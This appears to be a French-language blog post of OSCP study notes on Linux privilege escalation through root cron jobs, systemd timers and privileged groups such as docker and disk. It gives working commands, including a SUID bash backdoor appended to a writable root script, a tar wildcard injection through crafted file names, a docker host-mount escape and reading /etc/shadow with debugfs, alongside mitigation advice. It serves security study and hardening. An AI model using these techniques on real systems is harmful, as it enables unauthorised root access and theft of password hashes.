---
lang: fr
title: "Tâches planifiées et groupes privilégiés sous Linux"
permalink: /posts/linux-scheduled-tasks-and-privileged-groups/
date: 2026-12-27 10:40:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, linux, privilege-escalation, cron, groups]
description: "Trouver ce que root lance tout seul, vérifier si vous pouvez le modifier, et connaître les groupes qui valent root."
---

## Quand l'utiliser

Quand `sudo -l` et les binaires SUID n'ont rien donné. La question devient : qu'est-ce que root lance sans que personne ne le demande, et puis-je en modifier une partie ?

## Commandes rapides

```bash
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ls -la /etc/cron.hourly /etc/cron.daily /var/spool/cron/crontabs 2>/dev/null
systemctl list-timers --all
./pspy64 -pf -i 1000
```

`pspy` montre les processus lancés par les autres utilisateurs, sans être root. Laissez-le tourner quelques minutes : il révèle des tâches qu'aucun fichier lisible ne mentionne.

Cherchez ensuite où vos groupes peuvent écrire :

```bash
id
for g in $(id -Gn); do find / -group "$g" -perm -g=w ! -type l -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null; done
```

## Comment ça marche

### Quatre façons d'influencer une tâche de root

| Ce que vous pouvez changer | Résultat |
|---|---|
| le script lui-même | votre ligne s'exécute à la prochaine exécution |
| son dossier | le script peut être remplacé |
| un fichier ou un module qu'il charge | même effet, moins visible |
| les fichiers qu'il traite avec `*` | les noms deviennent des options |

`namei -l` montre les droits à chaque niveau du chemin. En lab, pour un script que vous pouvez modifier :

```bash
namei -l /opt/scripts/backup.sh
cp -p /opt/scripts/backup.sh /tmp/backup.orig
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/scripts/backup.sh
/tmp/rootbash -p
```

Remettez le script d'origine juste après, et supprimez `/tmp/rootbash`.

### Des noms de fichiers qui deviennent des options

Avec `cd /var/www/uploads && tar czf /backup/site.tgz *`, le shell remplace `*` par les noms des fichiers avant de lancer `tar`. Un fichier nommé `--checkpoint=1` est alors lu comme une option :

```bash
cd /var/www/uploads
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > run.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh run.sh'
```

Cela ne marche qu'avec `*` seul : avec `./*` ou un chemin complet, les noms ne commencent plus par un tiret.

### Les groupes qui valent root

| Groupe | Pourquoi |
|---|---|
| `sudo`, `wheel` | administration, avec le mot de passe de l'utilisateur |
| `docker` | lancer un conteneur qui monte tout le disque |
| `lxd`, `incus` | même idée, avec un conteneur privilégié |
| `disk` | lecture directe du disque, sans les permissions des fichiers |
| `shadow` | lecture des hashs de mots de passe |
| `adm` | lecture des journaux, qui contiennent parfois des secrets |

Pour `docker` :

```bash
docker run --rm -it -v /:/mnt alpine chroot /mnt sh
```

Pour `disk`, trouvez la partition, puis lisez un fichier avec `cat /etc/shadow` dans `debugfs` :

```bash
df -h /
debugfs /dev/sda1
```

## Erreurs fréquentes

- **Observer trop peu de temps.** Beaucoup de tâches passent toutes les cinq minutes, ou toutes les heures.
- **Oublier les timers systemd.** Ils ont remplacé cron pour une grande partie du système.
- **Un fichier aux fins de ligne Windows.** Le script échoue sur `/bin/bash^M`. Convertissez-le avec `dos2unix`.
- **Un nouveau groupe non pris en compte.** Il n'apparaît qu'à la prochaine connexion, ou avec `newgrp`.
- **`/tmp` monté avec `nosuid`.** Le Bash copié ne donne rien. Choisissez un autre dossier.

## Détection et atténuation

- Les scripts de root et **tous leurs dossiers parents** doivent appartenir à root et n'être modifiables que par root.
- Dans les scripts, utiliser des chemins complets et `./*`, ou `--` avant la liste des fichiers.
- Traiter `docker`, `lxd` et `disk` comme des accès administrateur. Préférer les conteneurs sans root.
- Surveiller les changements dans `/etc/cron*`, `/etc/systemd/system` et les scripts appelés, avec auditd ou un outil de contrôle d'intégrité.

## Références

- [pspy](https://github.com/DominicBreuker/pspy)
- [Docker : surface d'attaque du démon](https://docs.docker.com/engine/security/#docker-daemon-attack-surface)
- [MITRE ATT&CK T1053 : Scheduled Task/Job](https://attack.mitre.org/techniques/T1053/)
